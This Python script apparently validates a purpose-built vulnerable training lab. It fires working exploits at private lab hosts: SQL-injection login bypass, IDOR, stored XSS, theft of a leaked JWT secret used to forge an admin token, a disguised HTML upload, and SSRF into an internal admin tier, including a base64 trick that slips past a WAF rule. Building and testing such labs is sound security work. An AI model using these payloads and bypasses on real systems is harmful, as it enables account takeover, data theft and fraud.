#!/usr/bin/env python3
"""Midfield Capital lab smoke test — runs inside mf-pentest (DMZ+App vantage).

Checks every planted finding is live and reachable per the topology docs.
Non-destructive validation only (ROE Part D1).
"""
import base64
import http.client
import json
import ssl
import sys

sys.path.insert(0, "/project")

CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE

PASS, FAIL = [], []


def check(name, ok, detail=""):
    (PASS if ok else FAIL).append(name)
    print(f"{'PASS' if ok else 'FAIL'} | {name} {detail}")


def req(host, port, method, path, headers=None, body=None):
    c = http.client.HTTPSConnection(host, port, timeout=6, context=CTX)
    c.request(method, path, body=body, headers=headers or {})
    r = c.getresponse()
    data = r.read()
    hdrs = dict(r.getheaders())
    c.close()
    return r.status, hdrs, data


# ------------------------------------------------------------- QuickPay (Lab 1)
st, h, b = req("10.10.10.10", 443, "GET", "/")
check("QP index reachable (DMZ direct)", st == 200)

st, h, b = req("10.10.10.10", 443, "GET", "/.git/HEAD")
check("QP-005 .git source disclosure", st == 200 and b.startswith(b"ref:"), f"({st})")

body = "username=admin%27%20OR%201%3D1%20--%20&password=x"
st, h, b = req("10.10.10.10", 443, "POST", "/login.php",
               {"content-type": "application/x-www-form-urlencoded", "content-length": str(len(body))}, body)
check("QP-001 SQLi auth bypass (tautology)", st == 302 and "dashboard" in h.get("Location", ""), f"({st})")
cookie = h.get("Set-Cookie", "")
check("QP-003 session cookie without HttpOnly/Secure",
      cookie and "PHPSESSID" in cookie and "httponly" not in cookie.lower(), f"[{cookie[:60]}]")

# authenticated flows reuse the bypass session
sess = ""
for part in cookie.split(";"):
    if part.strip().startswith("PHPSESSID"):
        sess = part.strip()
st, h, b = req("10.10.10.10", 443, "GET", "/history.php?id=1", {"Cookie": sess})
check("QP-004 IDOR — any tx by id", st == 200 and b"pizza night" in b, f"({st})")

xss = "%3Csvg%20onload%3Dalert%28document.cookie%29%3E"
body = "to_user=alice&amount=1&note=" + xss
st, h, b = req("10.10.10.10", 443, "POST", "/transfer.php",
               {"Cookie": sess, "content-type": "application/x-www-form-urlencoded",
                "content-length": str(len(body))}, body)
loc = h.get("Location", "")
loc = loc if loc.startswith("/") else "/" + loc
st2, h2, b2 = req("10.10.10.10", 443, "GET", loc if loc else "/receipt.php?tx=1", {"Cookie": sess})
check("QP-002 stored XSS (note rendered raw)", st2 == 200 and b"<svg onload=" in b2, f"({st2})")

st, h, b = req("10.10.10.10", 443, "GET", "/")
check("QP-007 missing security headers", all(k.lower() not in h for k in
      ("content-security-policy", "strict-transport-security", "x-frame-options")))

# ------------------------------------------------------------- NeoLend (Lab 2)
st, h, b = req("10.10.10.5", 443, "GET", "/healthz", {"Host": "neolend.midfield.lab"})
check("NL WAF vhost path (FW-001/003)", st == 200, f"({st} via WAF)")

st, h, b = req("10.10.20.10", 8443, "GET", "/.env")
check("NL-002a /.env secret exposure", st == 200 and b"JWT_SECRET=" in b, f"({st})")
secret = ""
for line in b.decode(errors="ignore").splitlines():
    if line.startswith("JWT_SECRET="):
        secret = line.split("=", 1)[1].strip()

st, h, b = req("10.10.20.10", 8443, "POST", "/api/login",
               {"content-type": "application/json"},
               json.dumps({"username": "alice", "password": "neolend-alice-2026"}))
tok = json.loads(b)["token"] if st == 200 else ""
check("NL customer login (seeded account)", st == 200 and tok, f"({st})")

st, h, b = req("10.10.20.10", 8443, "GET", "/api/loan-application/1002",
               {"Authorization": f"Bearer {tok}"})
check("NL-001 IDOR — alice reads bob's application",
      st == 200 and b"bob" in b, f"({st})")

st, h, b = req("10.10.20.10", 8443, "GET", "/api/loan-applications?q=%27",
               {"Authorization": f"Bearer {tok}"})
check("NL-004 error-based SQLi (verbose errors)",
      st == 500 and (b"ILIKE" in b or b"error" in b.lower()), f"({st})")

# WAF blocking check (context: NeoLend sits behind CRS)
sqli = "/api/loan-applications?q=%27%20OR%201%3D1%20--"
st, h, b = req("10.10.10.5", 443, "GET", sqli, {"Host": "neolend.midfield.lab",
                                               "Authorization": f"Bearer {tok}"})
check("WAF blocks naive SQLi payload on NeoLend (context story)", st == 403, f"({st})")

# JWT forgery with the leaked static secret
def hs256(claims, sec):
    def b64(x): return base64.urlsafe_b64encode(x).rstrip(b"=").decode()
    import hashlib, hmac
    head = b64(json.dumps({"alg": "HS256", "typ": "JWT"}).encode())
    pay = b64(json.dumps(claims).encode())
    sig = b64(hmac.new(sec.encode(), f"{head}.{pay}".encode(), hashlib.sha256).digest())
    return f"{head}.{pay}.{sig}"

forged = hs256({"sub": "nadmin", "role": "admin"}, secret)
st, h, b = req("10.10.20.10", 8443, "POST", "/api/loan-application/1002/approve",
               {"Authorization": f"Bearer {forged}"})
check("NL-002 JWT forgery -> admin approve", st == 200 and b"approved" in b, f"({st})")

# upload -> stored XSS via content-type confusion
payload = "<html><body><script>alert('edr-will-see-this')</script></body></html>"
mp = ("--LABBOUND\r\nContent-Disposition: form-data; name=\"file\"; filename=\"report.html\"\r\n"
      "Content-Type: application/pdf\r\n\r\n" + payload + "\r\n--LABBOUND--\r\n")
st, h, b = req("10.10.20.10", 8443, "POST", "/api/documents/upload",
               {"Authorization": f"Bearer {tok}",
                "content-type": "multipart/form-data; boundary=LABBOUND",
                "content-length": str(len(mp))}, mp.encode())
check("NL-003a upload bypass (declared pdf, actually html)", st == 201, f"({st})")
st, h, b = req("10.10.20.10", 8443, "GET", "/api/documents/report.html",
               {"Authorization": f"Bearer {tok}"})
check("NL-003b retrieval serves text/html (stored XSS)",
      st == 200 and "text/html" in h.get("Content-Type", "") and b"<script>" in b, f"({st})")

# ------------------------------------------------------------- CoreBank (Lab 3)
st, h, b = req("10.10.20.20", 8443, "POST", "/api/login",
               {"content-type": "application/json"},
               json.dumps({"username": "dave", "password": "corebank-dave-2026"}))
gtok = json.loads(b)["token"] if st == 200 else ""
check("CB customer login (seeded account)", st == 200 and gtok, f"({st})")

# SSRF direct (app-tier foothold) — the documented MF-RISK-0042 pivot
target = "https://10.10.30.20:9443/internal/admin/transactions"
st, h, b = req("10.10.20.20", 8443, "GET", f"/api/fx-rate?provider_url={target}",
               {"Authorization": f"Bearer {gtok}"})
check("CB-001 SSRF reaches Admin Tier (direct)",
      st == 200 and b"T-1007" in b and b"flagged" in b, f"({st})")

# SSRF via WAF — raw internal URL should be blocked by CRS 931
st, h, b = req("10.10.10.5", 443, "GET", f"/api/fx-rate?provider_url={target}",
               {"Host": "corebank.midfield.lab", "Authorization": f"Bearer {gtok}"})
check("WAF blocks raw internal URL (CRS 931)", st == 403, f"({st})")

# SSRF via WAF — base64-encoded provider URL bypasses CRS (compat quirk)
enc = base64.b64encode(target.encode()).decode()
st, h, b = req("10.10.10.5", 443, "GET", f"/api/fx-rate?provider_url={enc}",
               {"Host": "corebank.midfield.lab", "Authorization": f"Bearer {gtok}"})
check("CB-001 SSRF via base64 bypasses CRS 931 through WAF",
      st == 200 and b"T-1007" in b, f"({st})")

# CB-002 override via SSRF (network-origin trust, no app-layer auth)
ov = "https://10.10.30.20:9443/internal/admin/override-transaction?tx_id=T-1007&action=clear_flag"
st, h, b = req("10.10.20.20", 8443, "GET", f"/api/fx-rate?provider_url={ov.replace('&', '%26')}",
               {"Authorization": f"Bearer {gtok}"})
check("CB-002 unauth admin override via SSRF chain",
      st == 200 and b"network-origin trust" in b, f"({st})")

# CB-004 .git exposure on the gateway (leaks overscoped CI credential)
st, h, b = req("10.10.20.20", 8443, "GET", "/git/HEAD")
if st != 200:
    st, h, b = req("10.10.10.5", 443, "GET", "/git/HEAD", {"Host": "corebank.midfield.lab"})
check("CB-003 .git source disclosure on CoreBank", st == 200 and b.startswith(b"ref:"), f"({st})")

print("\n" + "=" * 60)
print(f"SMOKE: {len(PASS)} passed, {len(FAIL)} failed")
if FAIL:
    print("failed:", FAIL)
    sys.exit(1)
